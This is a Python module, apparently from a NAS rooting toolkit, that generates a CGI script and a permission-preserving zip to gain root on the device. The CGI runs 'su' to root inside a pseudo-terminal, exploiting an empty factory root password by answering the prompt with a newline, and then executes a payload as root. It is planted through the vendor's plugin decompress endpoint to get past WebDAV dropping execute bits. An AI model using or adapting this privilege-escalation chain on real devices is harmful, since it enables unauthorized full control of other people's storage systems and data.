"""c03_02_cgi — 生成以 NAS 普通用户身份运行的 cgi，并打成保留权限位的 zip。

为什么是 cgi：设备上唯一「能执行我们文件」的入口是插件平台的 cgi 分发器。
它调起 `ui/<插件>.cgi` 时身份是登录用户（非 root），所以要借伪终端跑一次
`su -s /bin/sh root`（出厂设备 root 密码为空，不提示密码），再由 root 执行 payload。

为什么用 zip：WebDAV 上传不保留可执行位，原厂 `filemgr/decompress` 会保留
归档里的权限位，所以 cgi 必须以 0755 打包后经解压接口落地。
"""
import io
import re
import zipfile

WORK_DIR = "minas-root"
_TAG = "minas-root-oneshot"

CGI_TEMPLATE = r"""#!/bin/bash
# %(tag)s — 以登录用户身份被调用，借伪终端 su 到 root 执行 payload。
D="@WORK@"
printf 'Content-Type: text/plain\r\n\r\n'
echo "stage1_uid=$(id -u)"
echo "stage1_user=$(id -un)"
# su 需要一个控制终端；cgi 没有终端，所以放进伪终端里跑。
MINAS_WORK="$D" python3 - <<'PYSU'
import os, pty, select, time

work = os.environ["MINAS_WORK"]
pid, fd = pty.fork()
if pid == 0:
    os.execv("/usr/bin/su", ["su", "-s", "/bin/sh", "root", "-c", "sh %s/r 2>&1" % work])
out, status, start = b"", None, time.time()
while time.time() - start < 60:
    ready, _, _ = select.select([fd], [], [], 0.3)
    if ready:
        try:
            data = os.read(fd, 4096)
        except OSError:
            break          # 对端全部退出后读伪终端会报 EIO
        if not data:
            break
        out += data
        if b"assword" in out:
            os.write(fd, b"\n")
    done, status = os.waitpid(pid, os.WNOHANG)
    if done:
        break
if status is None:
    # 兜底：再等一小段，但绝不无限阻塞 cgi
    for _ in range(100):
        time.sleep(0.3)
        done, status = os.waitpid(pid, os.WNOHANG)
        if done:
            break
print("su_exit=%s" % (os.WEXITSTATUS(status) if status is not None and os.WIFEXITED(status) else status))
print("su_output=%r" % out.decode("utf-8", "replace").strip())
PYSU
echo "done=$(cat "$D/done" 2>/dev/null)"
exit 0
"""


def work_real(webdav_user, pool):
    """暂存目录的真实路径：WebDAV 根映射到 `/home/<账号>`。"""
    if not re.fullmatch(r"u?[A-Za-z0-9_]{1,32}", webdav_user or ""):
        raise ValueError("WebDAV 账号名不符合预期: %r" % webdav_user)
    if not re.fullmatch(r"[A-Za-z0-9_]{1,16}", pool or ""):
        raise ValueError("存储池名不符合预期: %r" % pool)
    return "/home/%s/%s/data/%s" % (webdav_user, pool, WORK_DIR)


def build(work_path, tag=_TAG):
    """返回 cgi 文本；路径含特殊字符直接拒绝，避免被拼进 shell。"""
    if not re.fullmatch(r"/[A-Za-z0-9_/-]+", work_path or ""):
        raise ValueError("工作目录路径含不支持的字符: %s" % work_path)
    # 不用 % 格式化：模板体内有 python 的 `%s` 和百分号，只能定点替换
    return CGI_TEMPLATE.replace("@WORK@", work_path).replace("%(tag)s", tag)


def build_zip(plugin, cgi_text):
    """单成员 zip，成员为 `ui/<插件>.cgi` 且标成 unix 0755（原厂解压会保留该位）。

    成员带 `ui/` 是关键：解压会在目标目录下再建一层以归档名命名的目录，
    归档名取 `<插件>`，落点就正好是 `<插件>/ui/<插件>.cgi`，不需要再 MOVE。
    """
    if not re.fullmatch(r"[A-Za-z0-9]{1,31}", plugin or ""):
        raise ValueError("插件名不符合预期: %r" % plugin)
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        info = zipfile.ZipInfo("ui/%s.cgi" % plugin)
        info.create_system = 3                 # unix：external_attr 高 16 位才是权限
        info.external_attr = 0o100755 << 16
        info.compress_type = zipfile.ZIP_DEFLATED
        archive.writestr(info, cgi_text.encode())
    return buffer.getvalue()


def archive_name(plugin):
    """归档文件名：解压后它同时是插件目录名（`<插件>.zip` → `<插件>/`）。"""
    return "%s.zip" % plugin


def pluginsrc_real(webdav_user, pool):
    """插件源码目录的真实路径（`pool0/plugin` 是指到 /nas 的软链，解压接口走真实路径）。"""
    if not re.fullmatch(r"u?[A-Za-z0-9_]{1,32}", webdav_user or ""):
        raise ValueError("WebDAV 账号名不符合预期: %r" % webdav_user)
    if not re.fullmatch(r"[A-Za-z0-9_]{1,16}", pool or ""):
        raise ValueError("存储池名不符合预期: %r" % pool)
    return "/home/%s/%s/plugin/pluginsrc" % (webdav_user, pool)


def parse_output(text):
    """cgi 正文 → {stage1_uid, su_exit, su_output, done}。"""
    wanted = ("stage1_uid", "stage1_user", "su_exit", "su_output", "done")
    fields = {}
    for line in (text or "").replace("\r", "").split("\n"):
        key, sep, value = line.strip().partition("=")
        if sep and key in wanted:
            fields[key] = value
    return fields
